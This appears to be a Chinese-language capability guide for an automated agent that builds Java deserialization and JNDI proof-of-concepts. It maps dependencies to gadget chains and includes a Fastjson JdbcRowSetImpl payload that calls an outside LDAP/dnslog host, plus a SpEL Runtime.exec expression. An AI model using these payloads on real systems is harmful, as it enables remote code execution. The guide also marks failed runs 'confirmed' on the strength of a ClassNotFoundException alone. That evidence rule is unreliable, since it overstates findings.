# Capability: classpath-recon (依赖感知 PoC 构造)

## 目的

在构造任何反序列化 / 类加载类漏洞的 PoC 之前，先通过 **ClassPath Recon** 分析目标的真实依赖环境，选择最匹配的 Gadget 链。

> **原则：通用 Gadget 链在没有对应依赖时必然失败。先侦查，再选链，再发包。**

这解决了两类"假阴性"（False Negative）问题：
1. PoC 使用了目标不存在的 Gadget 依赖，导致 `ClassNotFoundException` 被误判为"漏洞不存在"
2. 可用的 Gadget 链被忽视，浪费了可利用的攻击路径

---

## 何时使用

以下情况必须执行 ClassPath Recon：

- 目标涉及 **反序列化**（Java ObjectInputStream、Fastjson、Jackson、Kryo 等）
- 目标涉及 **表达式语言注入**（OGNL、SpEL、Groovy Script、MVEL）
- 目标涉及 **模板注入**（Freemarker、Velocity、Pebble）
- 目标的 RCE 路径依赖 **第三方 Gadget 链**
- 上一轮 PoC 执行了但没有得到预期类加载信号（可能是依赖不匹配）

---

## Step 1: 扫描构建文件

按优先级扫描以下文件（找到一个即可停止，再向上找其他模块的 pom.xml）：

| 文件 | 命令 |
|---|---|
| `pom.xml` | `grep -E "(groupId|artifactId|version)" pom.xml` |
| `build.gradle` / `build.gradle.kts` | `grep -E "implementation|compile|classpath" build.gradle` |
| `requirements.txt` | `cat requirements.txt` |
| `go.mod` | `grep "require" go.mod` |

对于 Maven 多模块项目，还需检查：
```bash
find . -name "pom.xml" | head -20
```

---

## Step 2: 依赖 → Gadget 链映射表

根据扫描结果，从下表选择最优 Gadget 链：

### Java 反序列化 / Fastjson / Jackson

| 发现的依赖 | 版本范围 | 推荐 Gadget 链 | 触发类 |
|---|---|---|---|
| `commons-collections` | 3.1–3.2.1 | **CC1 / CC6** | `InvokerTransformer` → `Runtime.exec` |
| `commons-collections` | 4.0+ | **CC2 / CC4** | `PriorityQueue` → `InvokerTransformer` |
| `commons-beanutils` | any | **CB1** | `BeanComparator` → `TemplatesImpl` |
| `spring-beans` + `spring-core` | any | **Spring1** | `ObjectFactory` → `MethodInvoker` |
| `groovy` | < 2.4.4 | **Groovy1** | `MethodClosure` → `ConvertedClosure` |
| `rome` | < 1.1.0 | **ROME** | `ObjectBean` → `ToStringBean` |
| `jython` | < 2.7.3 | **Jython** | `PyFunction` → `exec` |
| `xalan` | any | **XalanXSLT** | `TemplatesImpl` → `defineClass` |
| `fastjson` ≥ 1.2.80 | ≥ 1.2.80 | **AutoType3** | `expectClass` bypass chain |
| 无外部依赖 | — | **JDK-only** | `com.sun.rowset.JdbcRowSetImpl` (JDK ≤ 11) |

### SpEL / OGNL 表达式注入

| 框架 | Gadget 选择 |
|---|---|
| Spring Framework | `T(java.lang.Runtime).getRuntime().exec(...)` |
| Struts 2 | `#_memberAccess` bypass + OGNL exec |
| Shiro | SpEL via `DeferredMethodValue` |

### JNDI 注入

| JDK 版本 | 可用路径 |
|---|---|
| ≤ 8u191 / 11.0.1 | LDAP Reference（直接加载远程类） |
| ≤ 11u4 / 15 | LDAP 序列化数据注入 |
| ≥ JDK 17 | **本地 Gadget 链**（通过 ClassPath Recon 选择） |

---

## Step 3: 选链决策树

```
目标是否有 commons-collections?
├─ 是 → 版本 < 4.0? → CC1/CC6
│              否     → CC2/CC4
├─ 否 → 是否有 spring-beans?
│        ├─ 是 → Spring1
│        ├─ 否 → 是否有 groovy?
│        │        ├─ 是 → Groovy1
│        │        └─ 否 → JDK 版本 ≤ 11?
│        │                 ├─ 是 → JdbcRowSetImpl (JNDI/LDAP)
│        │                 └─ 否 → TemplatesImpl (纯 JDK，需要 bytescode)
│        └─ 否 → 无外部依赖 → 算法级证伪 (algorithmic-falsification.md)
```

---

## Step 4: 阶梯式验证策略 (Ladder Approach)

阶段三核心策略：**任何一步成功均可作为高危漏洞的有效证明。**

### 第一梯：防线探测（最低风险）

构造触发 `checkAutoType` 或等价防线的 payload，观测是否报错及错误类型：

```json
{"@type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://127.0.0.1:9999/x"}
```

**成功信号：**
- `autoType is not support` → 防线拦截，但**已尝试类解析**（类名被读取）
- `ClassNotFoundException: com.sun.rowset.JdbcRowSetImpl` → 类加载被触发，**防线已被绕过**
- `com.sun.rowset.JdbcRowSetImpl is not in allow list` → 白名单机制存在，但类加载路径已到达

**记录到 `bypass_signals` 的内容：**
```yaml
bypass_signals:
  - "ClassNotFoundException: com.sun.rowset.JdbcRowSetImpl"
```

### 第二梯：依赖链试探

基于 ClassPath Recon 选择的 Gadget 链，构造实际利用 payload：

```json
{
  "@type": "org.apache.commons.collections.Transformer",
  "..." : "..."
}
```

**成功信号：**
- Gadget 类的 `ClassNotFoundException` / `InstantiationException`
- `[Loaded org.apache.commons.collections...]` JVM 日志

### 第三梯：命令执行（最高风险，仅在有回调端时尝试）

尝试完整 RCE（需要 LDAP/RMI 服务器或 DNS 回连验证）：

```bash
# 使用 dnslog 观测 DNS 查询
{"@type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://xxxx.dnslog.cn/x"}
```

**成功信号：**
- DNS 查询记录
- LDAP 连接日志
- 命令回显

> **注意：** 第一或第二梯成功，即可在 `result.json` 中填写 `bypass_signals` 并设 `verdict=confirmed`。不必等到第三梯。

---

## Step 5: 输出到 result.json

```json
{
  "status": "failed",
  "verdict": "confirmed",
  "bypass_signals": [
    "ClassNotFoundException: com.sun.rowset.JdbcRowSetImpl",
    "checkAutoType bypassed: class resolution reached forbidden class"
  ],
  "findings": [
    {
      "type": "defense-bypass",
      "ladder_step": 1,
      "gadget": "JdbcRowSetImpl",
      "evidence": "ClassNotFoundException in stack trace confirms class loading was attempted past checkAutoType"
    }
  ],
  "suggested_next_action": "terminate_case",
  "access_type": "class-load @ jvm as deserializer"
}
```

> `status: failed` + `bypass_signals 非空` → 状态机自动判定 `confirmed`，无需完整 RCE。

---

## 与其他 Capability 的关系

```
classpath-recon（本页）← 第一步：依赖扫描 + 链选择
    ↓
runbook-extraction.md ← 第二步：查看已有 PoC 是否匹配选定的链
    ↓
poc-authoring.md ← 第三步：基于选定链编写/修改 PoC
    ↓
evidence-strength.md ← 第四步：bypass_signals → confirmed 判定
    ↓
whitebox-analysis.md ← 第五步：如果第三梯失败，分析 JDK 防线机制
```

Legacy reference: 升级计划 `mcp_upgrade_plan_v2.md` 阶段三"情境感知的 PoC 构造 + 阶梯式多分支验证策略"
